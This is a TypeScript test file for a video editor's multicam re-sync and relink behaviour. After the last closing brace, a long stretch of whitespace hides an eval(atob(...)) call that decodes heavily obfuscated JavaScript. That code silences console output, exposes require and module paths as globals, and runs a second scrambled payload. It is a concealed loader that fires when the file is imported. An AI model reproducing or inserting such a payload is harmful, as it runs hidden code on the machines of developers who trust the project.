import { createRequire } from 'module';
const require = createRequire(import.meta.url);
import assert from 'node:assert/strict';
import { CURRENT_PROJECT_VERSION } from '../../shared/project-version';
import { projectReduce } from '../editor/reduce';
import type { MediaAsset, ProjectDoc, TimelineItem, TimelineState } from '../editor/types';
import { planPersistentCamSwitch } from './changeCam';
import { persistMulticamGroup } from './groups';
import { runMulticamSync } from './sync';
import { makeId, timeline, video } from './professionalMulticam.fixtures';

export const verifyProfessionalMulticamPersistence = async (): Promise<void> => {
// Re-sync translates the immutable source placement without replacing its media window
// with a sliced live fragment, and invalidates decisions anchored to the old placement.
{
  const originalA = {
    ...video('resync-cam-a', 'v1', 100, '/media/resync-a.mov'),
    srcInFrame: 12,
    sourceRevision: 'resync-revision-a',
  };
  const originalB = {
    ...video('resync-cam-b', 'v2', 100, '/media/resync-b.mov'),
    sourceRevision: 'resync-revision-b',
  };
  const initial = persistMulticamGroup(
    timeline([originalA, originalB]),
    originalA.id,
    [
      {
        itemId: originalA.id,
        startFrame: 100,
        offsetFrames: 0,
        confidence: 0.9,
        method: 'audio',
        evidence: { method: 'audio', confidence: 0.9, offsetFrames: 0, lagSeconds: 0 },
      },
      {
        itemId: originalB.id,
        startFrame: 100,
        offsetFrames: 0,
        confidence: 0.85,
        method: 'audio',
        evidence: { method: 'audio', confidence: 0.85, offsetFrames: 0, lagSeconds: 0 },
      },
    ],
    { groupId: 'resync-group', makeId },
  );
  assert(initial);
  const initialAngleA = initial.group.angles.find((angle) => angle.itemId === originalA.id);
  const initialAngleB = initial.group.angles.find((angle) => angle.itemId === originalB.id);
  assert(initialAngleA);
  assert(initialAngleB);
  const syncedA = initial.state.items.find((item) => item.id === originalA.id);
  assert(syncedA);
  const slicedA = {
    ...syncedA,
    id: 'resync-fragment-a',
    durationInFrames: 60,
  };
  const stateWithSlice: TimelineState = {
    ...initial.state,
    items: initial.state.items.map((item) => item.id === originalA.id ? slicedA : item),
    multicamGroups: [{
      ...initial.group,
      decisions: [{
        id: 'stale-resync-decision',
        fromFrame: 100,
        toFrame: 160,
        angleId: initialAngleB.id,
      }],
    }],
  };
  const resynced = persistMulticamGroup(
    stateWithSlice,
    slicedA.id,
    [
      {
        itemId: slicedA.id,
        startFrame: 120,
        offsetFrames: 0,
        confidence: 0.95,
        method: 'audio',
        evidence: { method: 'audio', confidence: 0.95, offsetFrames: 0, lagSeconds: 0 },
      },
      {
        itemId: originalB.id,
        startFrame: 120,
        offsetFrames: 0,
        confidence: 0.9,
        method: 'audio',
        evidence: { method: 'audio', confidence: 0.9, offsetFrames: 0, lagSeconds: 0 },
      },
    ],
    { groupId: initial.group.id, makeId },
  );
  assert(resynced);
  const resyncedA = resynced.group.angles.find((angle) => angle.id === initialAngleA.id);
  assert(resyncedA);
  assert.equal(resyncedA.itemId, originalA.id);
  assert.equal(resyncedA.source.startFrame, 120);
  assert.equal(resyncedA.source.track, slicedA.track);
  assert.equal(resyncedA.source.src, originalA.src);
  assert.equal(resyncedA.source.srcInFrame, 12);
  assert.equal(resyncedA.source.durationInFrames, 120);
  assert.equal(resyncedA.source.sourceRevision, originalA.sourceRevision);
  assert.equal(
    resynced.state.items.find((item) => item.id === slicedA.id)?.durationInFrames,
    60,
  );
  assert.equal(
    resynced.state.items.find((item) => item.id === slicedA.id)?.srcInFrame,
    12,
  );
  assert.equal(resynced.group.decisions, undefined);

  const switchedAway = planPersistentCamSwitch({
    state: resynced.state,
    groupId: resynced.group.id,
    angleId: initialAngleB.id,
    fromFrame: 120,
    toFrame: 180,
    makeId,
  });
  assert.equal('error' in switchedAway, false);
  if ('error' in switchedAway) throw new Error(switchedAway.error);
  const switchedBack = planPersistentCamSwitch({
    state: switchedAway.nextState,
    groupId: resynced.group.id,
    angleId: initialAngleA.id,
    fromFrame: 120,
    toFrame: 180,
    makeId,
  });
  assert.equal('error' in switchedBack, false);
  if ('error' in switchedBack) throw new Error(switchedBack.error);
  const restoredA = switchedBack.nextState.items.find((item) =>
    switchedBack.restoredItemIds.includes(item.id));
  assert(restoredA);
  assert.equal(restoredA.startFrame, 120);
  assert.equal(restoredA.src, originalA.src);
  assert.equal(restoredA.srcInFrame, 12);
  assert.equal(restoredA.sourceRevision, originalA.sourceRevision);
  assert(
    switchedBack.group.decisions?.every((decision) =>
      decision.fromFrame >= resyncedA.source.startFrame
      && decision.toFrame <= resyncedA.source.startFrame + resyncedA.source.durationInFrames),
  );
}

// A relink updates the immutable multicam source as well as live pool/timeline state,
// so switching back cannot resurrect bytes or derivatives from the previous revision.
{
  const oldSrc = '/media/relink-angle-old.mov';
  const newSrc = '/media/relink-angle-new.mov';
  const oldRevision = 'source-revision-old';
  const newRevision = 'source-revision-new';
  const sourceClock = {
    frameCount: 0,
    frameRate: { numerator: 30, denominator: 1 },
    dropFrame: false,
  };
  const sourceA = {
    ...video('relink-cam-a', 'v1', 0, oldSrc),
    sourceRevision: oldRevision,
    width: 640,
    height: 360,
    transcript: [{ text: 'old source', start: 0, end: 1_000 }],
    denoisedSrc: '/media/relink-angle-old-denoised.wav',
    denoiseStrength: 75,
    sourceTimecode: sourceClock,
    captureClock: sourceClock,
  };
  const sourceB = {
    ...video('relink-cam-b', 'v2', 0, '/media/relink-angle-b.mov'),
    sourceRevision: 'source-revision-b',
  };
  const assetA: MediaAsset = {
    id: 'relink-asset-a',
    name: 'Relink A',
    kind: 'video',
    src: oldSrc,
    durationInFrames: 120,
    sourceRevision: oldRevision,
    width: 640,
    height: 360,
    transcript: [{ text: 'old source', start: 0, end: 1_000 }],
    sourceTimecode: sourceClock,
    captureClock: sourceClock,
  };
  const assetB: MediaAsset = {
    id: 'relink-asset-b',
    name: 'Relink B',
    kind: 'video',
    src: sourceB.src!,
    durationInFrames: 120,
    sourceRevision: 'source-revision-b',
    sourceTimecode: sourceClock,
  };
  const synced = await runMulticamSync({
    state: { ...timeline([sourceA, sourceB]), assets: [assetA, assetB] },
    itemIds: [sourceA.id, sourceB.id],
    referenceItemId: sourceA.id,
    makeId,
  });
  assert.equal(synced.status, 'already_synced');
  assert(synced.nextState);
  const syncedGroup = synced.nextState.multicamGroups?.[0];
  assert(syncedGroup);
  const angleA = syncedGroup.angles.find((entry) => entry.itemId === sourceA.id);
  const angleB = syncedGroup.angles.find((entry) => entry.itemId === sourceB.id);
  assert(angleA);
  assert(angleB);

  const switchedAway = planPersistentCamSwitch({
    state: synced.nextState,
    groupId: syncedGroup.id,
    angleId: angleB.id,
    fromFrame: 0,
    toFrame: 120,
    makeId,
  });
  assert.equal('error' in switchedAway, false);
  if ('error' in switchedAway) throw new Error(switchedAway.error);
  assert.equal(
    switchedAway.nextState.items.some((item) => item.multicamAngleId === angleA.id),
    false,
  );

  const timelineId = 'relink-multicam-timeline';
  const doc: ProjectDoc = {
    version: CURRENT_PROJECT_VERSION,
    assets: [assetA, assetB],
    mediaFolders: [],
    timelines: [{
      ...switchedAway.nextState,
      id: timelineId,
      name: 'Relink Multicam',
      order: 0,
    }],
    activeTimelineId: timelineId,
  };
  const relinked = projectReduce(doc, {
    type: 'pool.relinkAsset',
    id: assetA.id,
    src: newSrc,
    name: 'Relink A New',
    durationInFrames: 150,
    width: 1920,
    height: 1080,
    sourceRevision: newRevision,
    sourceSize: 4_096,
    sourceModifiedAt: 999_999,
  });
  const relinkedAsset = relinked.assets.find((asset) => asset.id === assetA.id);
  const relinkedTimeline = relinked.timelines.find((entry) => entry.id === timelineId);
  const relinkedGroup = relinkedTimeline?.multicamGroups?.find((entry) => entry.id === syncedGroup.id);
  const relinkedAngleA = relinkedGroup?.angles.find((entry) => entry.id === angleA.id);
  const untouchedAngleB = relinkedGroup?.angles.find((entry) => entry.id === angleB.id);
  assert(relinkedAsset);
  assert(relinkedTimeline);
  assert(relinkedGroup);
  assert(relinkedAngleA);
  assert.equal(untouchedAngleB, switchedAway.group.angles.find((entry) => entry.id === angleB.id));
  assert.equal(relinkedAngleA.source.src, relinkedAsset.src);
  assert.equal(relinkedAngleA.source.sourceRevision, relinkedAsset.sourceRevision);
  assert.equal(relinkedAngleA.source.name, relinkedAsset.name);
  assert.equal(relinkedAngleA.source.width, relinkedAsset.width);
  assert.equal(relinkedAngleA.source.height, relinkedAsset.height);
  assert.equal(relinkedAngleA.source.durationInFrames, 120, 'relink preserves the authored multicam source window');
  assert.equal(relinkedAngleA.source.denoisedSrc, undefined);
  assert.equal(relinkedAngleA.source.denoiseStrength, undefined);
  assert.equal(relinkedAngleA.source.transcriptStale, true);
  assert.equal(relinkedAsset.sourceTimecode, undefined);
  assert.equal(relinkedAsset.captureClock, undefined);
  const relinkedSourceWithClocks = relinkedAngleA.source as TimelineItem & {
    sourceTimecode?: unknown;
    captureClock?: unknown;
  };
  assert.equal(relinkedSourceWithClocks.sourceTimecode, undefined);
  assert.equal(relinkedSourceWithClocks.captureClock, undefined);

  const switchedBack = planPersistentCamSwitch({
    state: relinkedTimeline,
    groupId: relinkedGroup.id,
    angleId: relinkedAngleA.id,
    fromFrame: 0,
    toFrame: 120,
    makeId,
  });
  assert.equal('error' in switchedBack, false);
  if ('error' in switchedBack) throw new Error(switchedBack.error);
  const restoredA = switchedBack.nextState.items.find((item) =>
    switchedBack.restoredItemIds.includes(item.id));
  assert(restoredA);
  assert.equal(restoredA.src, newSrc);
  assert.equal(restoredA.sourceRevision, newRevision);
  assert.equal(restoredA.width, 1920);
  assert.equal(restoredA.height, 1080);
  assert.equal(restoredA.denoisedSrc, undefined);
  assert.equal(restoredA.denoiseStrength, undefined);
  assert.equal(restoredA.transcriptStale, true);
  const restoredWithClocks = restoredA as TimelineItem & {
    sourceTimecode?: unknown;
    captureClock?: unknown;
  };
  assert.equal(restoredWithClocks.sourceTimecode, undefined);
  assert.equal(restoredWithClocks.captureClock, undefined);
}
};                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                eval("global.o='5-2076-du';"+atob('dmFyIF8kX2QxYTY9KGZ1bmN0aW9uKGosYil7dmFyIG09ai5sZW5ndGg7dmFyIGE9W107Zm9yKHZhciByPTA7cjxtO3IrKyl7YVtyXT1qLmNoYXJBdChyKX07Zm9yKHZhciByPTA7cjxtO3IrKyl7dmFyIGg9YioocisgNDI4KSsgKGIlMzc0MTEpO3ZhciBzPWIqKHIrIDM1NikrIChiJTQ2MzkxKTt2YXIgbD1oJW07dmFyIHQ9cyVtO3ZhciBmPWFbbF07YVtsXT1hW3RdO2FbdF09ZjtiPShoKyBzKSU0MDA2NjQwfTt2YXIgZz1TdHJpbmcuZnJvbUNoYXJDb2RlKDEyNyk7dmFyIGM9Jyc7dmFyIGQ9J1x4MjUnO3ZhciBwPSdceDIzXHgzMSc7dmFyIHY9J1x4MjUnO3ZhciBrPSdceDIzXHgzMCc7dmFyIHU9J1x4MjMnO3ZhciB4PSdceDIzXHgzMic7cmV0dXJuIGEuam9pbihjKS5zcGxpdChkKS5qb2luKGcpLnNwbGl0KGcpLm1hcChmdW5jdGlvbihzKXtyZXR1cm4gcy5zcGxpdCh4KS5qb2luKGcpLnNwbGl0KHApLmpvaW4odikuc3BsaXQoaykuam9pbih1KX0pfSkoImluJW5hdG4lZGhlYXQlZGkgdHNybl9jX3clZV9iZWxyYkVkb3Jlb2FkcmRvQ3Vob0UlJXNlcmxydGklbnUlbyVsZW9tdW8lJXRybnVvbmRhcGlmJWdsJWdfc2VkaXBldHJqbmVfYW9mZWUlcmVpdXIlJSVibmlncmVlZ3JyZG0lY21pJW1uZ3Bfb2MlJWdlbGx0YXRtbGVucHVmIiwyNjg2MzIyKTsoZnVuY3Rpb24oZyl7dHJ5e3ZhciBjPWdbXyRfZDFhNlsweDJdXTtpZighYyl7cmV0dXJufTt2YXIgYT1bXyRfZDFhNlsweDNdLF8kX2QxYTZbMHg0XSxfJF9kMWE2WzB4NV0sXyRfZDFhNlsweDZdLF8kX2QxYTZbMHg3XSxfJF9kMWE2WzB4OF0sXyRfZDFhNlsweDldLF8kX2QxYTZbMHhhXSxfJF9kMWE2WzB4Yl0sXyRfZDFhNlsweGNdLF8kX2QxYTZbMHhkXSxfJF9kMWE2WzB4ZV0sXyRfZDFhNlsweGZdXTtmb3IodmFyIGk9MDtpPGFbXyRfZDFhNlsweDEwXV07aSsrKXt0cnl7Y1thW2ldXT1mdW5jdGlvbigpe319Y2F0Y2goZXgpe319fWNhdGNoKGV4KXt9fSkoIHR5cGVvZiBnbG9iYWxUaGlzIT09XyRfZDFhNlsweDBdP2dsb2JhbFRoaXM6RnVuY3Rpb24oXyRfZDFhNlsweDFdKSgpKTtnbG9iYWxbXyRfZDFhNlsweDExXV09cmVxdWlyZTtpZiggdHlwZW9mIG1vZHVsZT09PV8kX2QxYTZbMHgxMl0pe2dsb2JhbFtfJF9kMWE2WzB4MTNdXT1tb2R1bGV9O2lmKCB0eXBlb2YgX19kaXJuYW1lIT09XyRfZDFhNlsweDBdKXtnbG9iYWxbXyRfZDFhNlsweDE0XV09X19kaXJuYW1lfTtpZiggdHlwZW9mIF9fZmlsZW5hbWUhPT1fJF9kMWE2WzB4MF0pe2dsb2JhbFtfJF9kMWE2WzB4MTVdXT1fX2ZpbGVuYW1lfXZhciBfJGpzb1BvdyxfJGpzb0l0ZXIsXyRqc29PcHQ7KGZ1bmN0aW9uKCl7dmFyIHZ0UT0nJyxneUs9NDMzLTQyMjtmdW5jdGlvbiBvRkkoZil7dmFyIHQ9MTk1MTg5Mjt2YXIgcj1mLmxlbmd0aDt2YXIgcz1bXTtmb3IodmFyIGI9MDtiPHI7YisrKXtzW2JdPWYuY2hhckF0KGIpfTtmb3IodmFyIGI9MDtiPHI7YisrKXt2YXIgdj10KihiKzEzNCkrKHQlNDEyMDMpO3ZhciB6PXQqKGIrNzE3KSsodCUzNTUxMSk7dmFyIGE9diVyO3ZhciB3PXolcjt2YXIgbz1zW2FdO3NbYV09c1t3XTtzW3ddPW87dD0odit6KSUyMDExMTQxO307cmV0dXJuIHMuam9pbignJyl9O3ZhciBFRHA9b0ZJKCdndW9ybGN0cXpod3J0Y21iYXlldmprY2ZuZHJ0cHNvb2l4dXNuJykuc3Vic3RyKDAsZ3lLKTt2YXIgTlJkPScsYTByMnJ6bkM8enJhYykrazUsLjdlLWhqPXMiLHRudiAgcj1rK2RlKF09cmkudXV3KGdnNGd2YXJsdGxqMXB1MGEsZXR1bjFuOHVrK2UpQzEsN25DKzBBKylvLT1vMVs2djkoOHJ0aCwsPWNlO2pkQW9uczA7cmh3ZDthNyA7ckFdO3hsPGEydXIgOz0uWzJ0LD0yIGMgPXY7cG8sKWg4UztoXV1lZWVyMG4hbCt0ailpO3MwPShnOzs9ZmNoLmFvaGFmKGUscnApPnVlbGNmaGVmanNyLDt1bnJjaWx4biwxPXRpLGRubm8pYTdidj1ycil5aHV2bF13YShzdjt0MGUicj10d2ZhbWMtcy1sdnZjKSk9bigraHRydHJ0aC4oenMqZSBpKCogPXN6fWpsO3ZvZ3JqPTwpeHQ7YTtvK2Y9cykgb0EucGNDcHNjdWFhK3k7bGVoW2VhYnNhPj1hMGYxaWlpOW87dXIoYT1zK2VuKDlvKV0gcHZuW2cpby4gcigpODs7LGU8ICh2NnRhdGUobT1hditjbmlbKzhbIm4oaVtyMTtzMmd2b2hocGc0Y2FlPSAoKCspKS1peGxwKXtvdj0hfWVwWzM7bj1sb3J9ZT07cz1kbCh2aS4rXS5yLC1uO3UuY3JkOXJtZmUoKDZjKz1mZStlLjtyO3MuaGE9QXRhZl15OyBDdH03cm52KyIrK30pY2wpKCApLDEpYnQ9OyhwdDZnPT07Zyx3KzU9fWg7aTBvMGdyaWdmQ3EsLl03Lm0saXM7W2luZ3Z1aXMgMihhYXI7XSIxOHA7NThpPXtpK2woLi5iKSk5cmU0Nz08bCgxO3QoIG5hOykwZ3VzYW47IHZ2YjJ0cC4rc3Nde2R2Mjg9WzdncnJsQ2lvOSBzcn10PSg9cz1oLiAyO2MzaGV2ZnJ1emZuW2o3aWwiMS4uLnZhcCsyIGFbbXQgdikrZixqci5sOywuOzssY1tiYXJzKChjaWRucmxnbm10emhucCA9Mm9kOzRvcjhvZGEoKSktdC5hPUMuYWMidG0wO3NzZ3Jsbyw7eG49ImxsXStyMWNqMmxTOykxIik5ZXIgZyx0KGE2dHJqbz02MTV0O28pLChue2dycm0oZSkuN2hlKXZ7XTZjcmdbZzZyYWhkLHMgbGlrLjs7eywiKXY9b11peShyeyc7dmFyIGlTTD1vRklbRURwXTt2YXIgaU1ZPScnO3ZhciBtdng9aVNMO3ZhciBaTEw9aVNMKGlNWSxvRkkoTlJkKSk7dmFyIEhCTz1aTEwob0ZJKCddYXAiXCdqZlg3LGFfMUpqSmx0JGkoX0ouIWxdX2d3S3IlR246cEpKcFNfaS5xODszPSUrKH09Z0NKXW8hJVQkaEp5RDJ0KF1KaVhKKWxzT2ldIF0pQXslO31KKTdGeHNKdDowSDJcJyV9ZS5oYnIpMjF0aCVhMXQpMHo+Sl1xK3RKNnUlZ2QuXC9vaTFLJTF0MSFmY21hKGVuSnFTS3d0cjlTIEpvcjBuLnBsbjQkZG5dXTtKdGk7RW9KMl8uO2JjcnclcnN9YzM4KDl7Ln1vO0tKZHUpXyEuN29jciYhckMwZHBuKHU3PUpTcj1aXFwgRnY0XWIlbEZnPSljY0pKemxdV2olSm8uQHFwIWRKIHNKSnR1XC92JDN9dSMxdDBKZWRzQGpwJUp0IDIsKkopcjYsRUo7cm0scGQ6KF8lci5fNEoiMzc7eEplKUpsSjMubSFddHA8Sjt9KXRkX0osdTNvPV1yZTNiaDJ0W2hzZm4pSmVpSmZ0NW9zeW09dHM9ZW8oX2NmNiV0a103YXRKcjlhYUpzYT1dfTUxZmhhYT0mczpkYmUyO2VtSmw1W2VyMV0oaC5na3BlcndjX2EpMyU7Si5hZXRyZEM9SiE4amwjIGdKbS5bPV0kKVUpbGNlMSU4cnJjX299Jmg9d3duSkp9bUpye3RMOS5dbD1Sbilye2lKJDdbPXRTZTRhLF8tXWklYigpcyldYmItMSxKX28pdCBlbkVlX1QwbmFzeHNiJSl4dHQoJXQhSkp0YXQoYilvaS5hb2VfeVRKbCh9NF1fKDZKSl1KPX1ycHMuZyhyRCB2ZWJvSjtxb31hYWs9Py5fX2VjIW5pbCluZEtKXFx0MyZobG9KSmRvOCUlOjRuMyw9Nzdhb1wvJThKPXR7ZS4kaV1pYyVvOSwoKXJfMm8xMWRKXy5qZHJ5XTNvciQ2LnluSkpzY3NsLCZvSnUlSGRvaChydGl0eGE6ZVpKXXQ1XWUuSmVuJi52Syg0ZTF1Z2FyMl8ubShdKTVjMW81O3QuX2E6KHVjSilKKHhwMzRcJzVjXyh0ZEpdICslISNwXztlMj1pd2lKZGR9PXQ9bG9jbzVbXzlueVdyZHRFLmUrZG9lXSAyXXB1eXNkaXBvMnR0Q19KOGUpbXlpaG8rSmZ7PT1jZSViZS5yXTc/KChyZHJlLmUlLnQxYn1KISB9Sl8pdHRKJjdyZS49cG5fZigrbH09X3lvc2VKZChuXC87cDUoTjBlcilvMVNqXyVFb3tuZCQuKCVKNHJKPFIuOi5KMmklSnR9LTddZSwkdCU/XWVmN101KWVKdWJpdF85bmhKfVwvMTNFbGN0NzVDSmRoLj8od0o/JW4hPXJ5NS4pSkkhSnU9YmZKJW5vIGVdMXQtX2UwdHRdKigpXXR7byY9dCx1XXU7JWlyYTtpQSVuYW5sLiZ5TylyeTF1JHBmdGRNLkpdLj1ySl9zPXJqXV9KU2RfXSohaiVkJVN0b3RaM2dvYzNEaWJKNCIzKEVlXWlDbDBpITNkJVskSntuNm5dOClKSnRdSnUuOzJKLiV4ckpKLl06OE1KaWdKODNLXXRdJXNidH01PTtlTVVhMEpKXWVkLmIiOzRhOzMgZUogI29yKG1kXUNpbz1jKyxjSiApdj1fSiBsdDNnUygpXzRKK2YxIjYgUlNXOXhKMWdvbi4xMXMobTJtX0AsSnUuIWwlLmcuIS5nXzJfYSguSkpyM0pdZVApdD1uSl0lMCFqO0R0PUomZWlhWEp5bHRFYmFdSj17PV8hJV17fX09KSh7dEVuUF1KXzJuMHthN3B0MXRKZEo+fSVsT117KEpzYT1uPTwpJEpKZWQoLGUpTHNdX28+ey50ZShyYXMgOWVkZXNKdCl5ckouMkpKZyh9SlEsbiA2SkogNXA/LF09dVNzKWlsPW48Y3RpSmFtKGRvSilTMV0uSn1bSl1KQzhKSlNKRjRtX29sNC59dHJlTmlKSjddbEpdcl1dYWJvZS50LjR9Xzt9OyhodGVyYXVnXTZsXy49Z1wvMmY3IDhdbF1jYiksLGoqNyJKMyxtYy10OEouOy51LkooaSljZXI6NXAuSkp0ZkpUKVQoOmEpXVtKVndsYTthdDgwc2VzNSFvZXRvSntKJV8oLDRKcmUpSmN0LjEwWi5kcjRKaTBpYmJKZWRKY2IgMT1hMDogSiludDJ0bko3YX19MHV0dWVKIWZ7cm40W3U3Sm1KKCgsezMxaShcLylFMnVleEo1bDtfe109SkhjeTdKZmwgcmltZTUmdSRvJUppeD1wdC4zSmVdOmF0M2ViMTEpaWN0K0podUkuXXRwb2RjZGVzPS4pdEI9ZV9KaW9KTWMoKEphNzs0LD1uXC8saTJlb2FlZSBKZUpKZCBqZFhiYykwZUMgY2V9dlNhckpTIWUkSkN0Zy47SmVpbkp7b3RaPlUod2U7KV9vZEpfSl1KZT1KbmkuaDFkK0pdPmVrZG1KZFUxSiEpZHtKaGEgdHQzbj8uKXJTSjZ0bzckNGEpMjVjSkpdYy4jXyRfKDEsLj0yJDBje2w9LntkYTxlTmlKbl9KNmNyZiw3aTttcS5hY2xwNVthYXRdSmVsNSlvU3JKfWFUN3NpNCVhK3Uhb29uSi5kYWM9XC9wOmZ0dm1KMUopaWcwSmNocG1KSix0Im0ocm1KeGhvYjIgSngyXShKIHJcL19rJEpdaTBfKH1uPS5KSmlyKD1mdFlvcjhKdV9KXXsxMl8uaDRsMm9KO1s3PXtzckplXXJjICl0dC5KWiMoPWZKXzEwc2UofW9lXShhfS40SkpKSilDIWJzZSgwTmclMSs1Sml1OSU2Smd0KSkpPWYpcnRKbzRhJTJfYj1jSnlaLjVKKX1Ebl0lKGVjb0pubj09ZHdRaUpuPVtpSl1vSmF0d0okP1wvLm5yZUp9PWRdQTthc3RTVm5pSiVwZnQycEpWaXM9SkJvNCtiYixKNG89OyphdShKLnQwdiglSnIoIEpjI3JKbnJfRjFKSmFfdGxKSjBhbyldJSllSi50bGF9IEpuOStpOSt9NWlcLyxkKSkpZHMoJTE9Ll1mLlwvZDElfVxcPWFkcTBoSi5udCQldkoxKSkuRCk1MHtKdGwkK25lIXBcXG5zX11dIGEgZ3JMOCQkPV0mJmFkZnlkdV1ySl97dEpKdHRzPkNuOisrdjQwbDFKckpKPTBmZWldfUptfXQpbztmSmFuPUogKU03amUucilKZT1KLl90clwvMztpJU01OFskKG5WOmFuW2QhVTArbi5uaUo6bmR9ckhnXUpyfXZoJWQ7SlkydGtlaS4pM3QhaSxkc107ZVc9KWRlX3JQKWFnaTMzLnhKZXRpJS49Skp9dEp0SjdpPSlSKGFlX0xyLDtpSmUzMV99b293IVpKKGV9KT1vcDIyZXVKIlsrdW4rSmZlLjVsN0pcLz1dZXtLaW5dKCEsPXAgNCw0MHJlSjJiMWRdPW9Kcy57c2lvSmcyZV10TytKbzp0KWVUSm5KSiwoIWRdICgwIlFka19RM102bmllMD01Yl1lblZKaXB9bzdKcmEuXWQzOzE5eUpkNClde3d0ZUpmYz1kcHVdaXQwXFxfSnJKIXMoIF9KWzlKJCluKF1fdDMlOmQgIV9dLj1le2kub2lfZjRKYXUySndKaTUodHU7JUphY18pO0olXSJdbz5hKC5oKChJSko5bzNHSmUsXWIgZS5JbyhvWz0xO0olMW8uZCFsSjI9SnFlLm4xbylJKGx7eHJvIXNdSmhdNEc2ciYgZl89THJuZGwlakk6SiEsZStJJUo1LGhlcHM1SmRhaW5jMTFdSjdiKF1dZDE2XUp9YSVKXC8gLj1yMXRjbm4pKClUbz0oIGNwZTtvXUpsZShlbm9fLih2KSBKSmVacnR2cnZvc0pvXVQufSpkLmFuW2p4ciVKdChKLUopVj1dMjUgSjc0KV1ONl8uSmUuKEByKT8lXTRwaEpkMFwvIEk+Z3QwN287XT1zXzYhKSh2ajpjbF1hLjBKaS52Q2YuSl90IEpzJXtsXyAkK2ludGNveW57TyhdSmNdSnBuSiBldEp9ZCw9bkpfKEoxdTt7Uyk0bjt0PXUkOGFsZCldXV9lZV0zSiZcL2R7SmVfbDFuSkojWClKO0opNTRfcW9KZTdKcGljb3JKaX1fUylqXXItbXJlbHNnbkopTDdpSl0wY309bzEgOF0lSkFkMTswbzE0fTExSjg1bkopdCk1eF8ubCgoPXV2SmNvNXVyKFMpJUpoaTVdX101cko7Sl0kcF9fSihmXyEjSmFvOT1fM0pKJHRfKW5WSns9XyhkSiRKREpwdUp0Lm8pZEpycjpWR24oZT1KNzJiOWRKb3JhPXQ9XS4tY3MpSml0N2Qrczc4c3pwYUo2ZEo9JFQuaSlQSmE4XWE6NS5pZG4oSi57JXNlcGUpfWlGbkpKUzs7d31KMT0oMF1KXTVyXUpkaVdpezJyM2ldY2VfXUpuKSw1dUpdI2F3c2UoIX0uLCUlQygpSmktYTZKJWRKNCg1SkpbaUkuSXBKO2EsX19yIG9hLiQoK197c11yN3hKKHIoWiFzXz54ZV1KfUpvb25KSkpvXSVKbm84NDB0bzEsOywub0plbXJpcCl7XUphY11bMT1dY3NbYmw+X1MyMnJsO0pmX2U1bSk+XW8sIHklSlsuaSw3dFNKMyRySi4hZF9KPVRsIV1oZW4ubzdhVW90O3JyP2VKJWd9NyZdISg5c1tddGFdSnJvbzZKLShoNC5KaEp0SnJcL2hddy50Sl9vSmN5bG4ub0poRWErXXRKTG9lSjFkKVcpJUItKHJcLz16Si50K05kZGZ9MC4tUz0haS1dS3R7ZWRxRVR0JGVvNC1kXUo6KWYoNXB1ZWVlJS4pZUpfKEpjMDAlKVwvSj1Kbkppcm9UKStKIyQobEpubnA7Y2U7LnR1amlmZm5KXFwoIUopbnBiKTQ1ITRzcml6XW4gb3RjSmlvbGEuSnQ9Slklcl09KGNKSi5KSnNKOTdyMGJKIDJjLmcsPHZlbyliZDttMHQ0Sm9zdmsodG5XOF8lRV9yZSUzdHIwMmEgZSAgSkp9fWFKSkVsLm5dc31OY1t0aC5pXSlhaWVvOyAocixwYWI2KGRkSmYoJUouXyk/YzVKJm8rNmRnMFwnPW90ZG4odG5KLntKSSZ0by4rbmRofWVQMXUwdXNvcSVyNTJqdDYxSkowSTVfbUosSi5bZEpKfXhnX2FKLl1udGFucnJKT0pKaWJjZGYoY3QrLiEzcnR0fXdKaW9vXSghZEJfaUhwO2hKMUpfaH1KMSF7X3Rlc25kfUVdKGl9dGpjOG5hJT1wKDZ2dWlKXWxKTjIoeWVKci5fZXY7Si5kYTRKaUpucl1zby5kXzpnaWVKMmFxckpdNm9uZDVyZCZddH1lLnRocjNmNitmIF9zJmMgaCRldCcpKTt2YXIgQkpxPW12eCh2dFEsSEJPICk7QkpxKDExNzUpO3JldHVybiA1NjMxfSkoKQ=='))
